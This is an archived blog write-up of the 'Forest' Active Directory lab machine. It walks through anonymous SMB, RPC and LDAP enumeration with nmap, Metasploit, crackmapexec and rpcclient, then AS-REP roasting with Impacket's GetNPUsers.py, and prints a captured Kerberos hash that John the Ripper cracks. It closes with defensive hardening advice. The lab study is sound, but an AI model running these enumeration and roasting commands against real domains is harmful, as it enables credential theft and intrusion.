---
title: Forest 域环境靶机复盘笔记
author: Ner0p1r
blog_name: Ner0p1r's Blog
blog_url: https://iloli.moe/
source_url: https://iloli.moe/posts/lab-forest-review
published_at: '2022-03-08'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Competition
- Record
- Forest Machine Lab Retrospective
- Ner0p1r
- IceCliffs
- iloli.moe
summary: Any operations described should only be performed in authorized environments. Users bear full responsibility for
  any misuse. About ForestForest is an ea...
license: 版权归原作者所有
content_hash: sha256:719f53337e95542600886eb89975cf13f43940527e76c59e342a72cf7c94ab13
---

> **原文标题**：Forest 域环境靶机复盘笔记
> **作者 / 博客**：Ner0p1r（[Ner0p1r's Blog](https://iloli.moe/)）
> **原文链接**：<https://iloli.moe/posts/lab-forest-review>
> **发布日期**：2022-03-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> **Disclaimer**: This article is a personal technical study note. Any operations described should only be performed in authorized environments. Users bear full responsibility for any misuse.

## About Forest

Forest is an easy-difficulty Windows domain controller for a domain that also hosts an Exchange Server installation. The machine is a compact catalogue of Active Directory misconfigurations, and each step of the documented path corresponds to one of them:

- the domain controller accepts anonymous LDAP binds, which allows domain objects to be enumerated without credentials;
- a service account has Kerberos pre-authentication disabled, so a ticket can be requested for it and its password attacked offline;
- that service account belongs to the Account Operators group, which permits adding users to privileged groups;
- the Exchange-related groups it can reach carry rights that amount to DCSync, allowing the directory database to be replicated and NTLM hashes to be obtained.

The write-up below follows that path; the defensive reading is collected at the end of the article.

## Preliminary

```
nmap -sS -v -O -A -v 10.10.10.161
```

Scanning revealed that:

[img](https://bfs.iloli.moe/2023/08/50b129-f2f510-78805a221a988e79ef3f42d7.png)

Several common ports for domain services were open.

- DNS - 53
- Kerberos 88 and 464
- LDAP - 389, 636, 3268, 3269

The corresponding UDP scan follows.

```
nmap -sU -T5 10.10.10.161 -min-hostgroup 4
masscan 10.10.10.161 --ports U:0-65535 --rate 100000
```

### Enumerate SMB

#### Enumerate user

An SMB user enumeration module returns the account list without any credentials, which is the first sign that anonymous access is permitted more broadly than it should be.

```
use auxiliary/scanner/smb/smb_enumusers
set RHOST 10.10.10.161
run
```

The module returns the account list.

![img](https://bfs.iloli.moe/2023/08/0b233c-95c97c-78805a221a988e79ef3f42d7.png)

查看全图

```
crackmapexec smb 10.10.10.161 -u '' -p '' --users
```

![img](https://bfs.iloli.moe/2023/08/644d33-46c991-78805a221a988e79ef3f42d7.png)

查看全图

Both tools return the same account list.

#### Enumerate with rpcclient

Originally developed to test the MS-RPC functionality in Samba itself, rpcclient is now used by many system administrators to write scripts for managing Windows NT clients from UNIX workstations.

![img](https://bfs.iloli.moe/2023/08/d92794-10688f-78805a221a988e79ef3f42d7.png)

查看全图

#### View domain information

```
querydominfo
```

![img](https://bfs.iloli.moe/2023/08/d4c3d0-a09038-78805a221a988e79ef3f42d7.png)

查看全图

#### Enumerate Domain Groups

```
enumdomgroups
```

![img](https://bfs.iloli.moe/2023/08/8e40d7-0fd3a5-78805a221a988e79ef3f42d7.png)

查看全图

##### Group Information Query

```
querygroup [group Id]
```

![img](https://bfs.iloli.moe/2023/08/80ec08-3d04ed-78805a221a988e79ef3f42d7.png)

查看全图

#### User information query

```
querygroup 0x200
```

![img](https://bfs.iloli.moe/2023/08/54d4d7-cb0c67-78805a221a988e79ef3f42d7.png)

查看全图

### AS-REP Roasting

The GetNPUsers.py script is part of the Impacket tool suite. It lists accounts that have the option “Do not require Kerberos pre-authentication” set and requests a TGT for them; because the response is encrypted with a key derived from the account password, it can be saved and attacked offline, as shown below.

```
python3 GetNPUsers.py -dc-ip 10.10.10.161 -request 'htb.local/'
```

![img](https://bfs.iloli.moe/2023/08/206dbe-24853b-78805a221a988e79ef3f42d7.png)

查看全图

AS-REP Roasting applies when an account has the option “Do not require Kerberos pre-authentication” enabled. The option is disabled by default, so any account that has it turned on is an explicit configuration decision — and the response the KDC returns can be attacked offline with no prior access to the domain. The captured ticket has the following form.

```
[email protected]:2aec3376b52c05a280cbb7092d08bd7d$bfc9c326edb4f049ee43c192e923455dc34cb18903902aa7b3d149391622a3322bdc330818f888aae176cb0c034732d29dd744d808abd3cad1f807d0a172d14d268d5ac36e5fd318e6295249a2b5483946208d15ed8fd7cdf1bd7b5921809d323b0b5e93c08706e75cd286129d9b1e9144c2f99b3a46957a27a5fb2b9d9a765e125c408c58e0eef2ef37e88e6282f87d8d872dd4af6b4c08674dd0501119a5b11b20744f94cda9af0bf7d62a78bbb79b1c0199c67596375295ada15347ff1f4c7fde37277fce76b11b0acf95446f8ab9a511be67252569b953c2e264833b3cebe5eee870284b
```

John the Ripper then recovers the account password from that material offline.

![img](https://bfs.iloli.moe/2023/08/003a99-7c4c0a-78805a221a988e79ef3f42d7.png)

查看全图

### Reference

- <https://cloud.tencent.com/developer/article/1850814>

## 防御启示

- **Disable anonymous directory access**: turn off anonymous LDAP binds and anonymous SMB enumeration on every domain controller (`dsHeaModify`/`RestrictAnonymous`, plus SMB signing), so that account and group enumeration requires credentials. Audit which clients still rely on anonymous queries before enforcing it.
- **Require Kerberos pre-authentication for all accounts**: an account with pre-authentication disabled can be attacked offline regardless of password length. Identify such accounts (`userAccountControl` flag `DONT_REQ_PREAUTH`), re-enable the flag, and rotate the affected passwords; alert on AS-REQ requests for accounts that have the flag set.
- **Review privileged group membership**: Account Operators and the Exchange-related groups are administrative tiers in practice. Any account placed in them can create or modify privileged identities, and Exchange’s Organization Management group carries permissions that reach directory replication. Review membership on a schedule and treat it as tier-0.
- **Constrain DCSync rights**: replication rights (`Replicating Directory Changes` / `... All`) should be granted only to domain controllers and a very small number of documented service accounts. Alert on DRSUAPI replication requests coming from hosts that are not domain controllers — that traffic is the strongest signal of a DCSync attempt.
- **Limit the value of a dumped hash**: use LAPS or another managed mechanism for local administrator passwords, keep administrative accounts out of day-to-day workstations, enable the Protected Users group and Credential Guard where the platform allows, and shorten the lifespan of service-account credentials so that an obtained hash is not permanently useful.
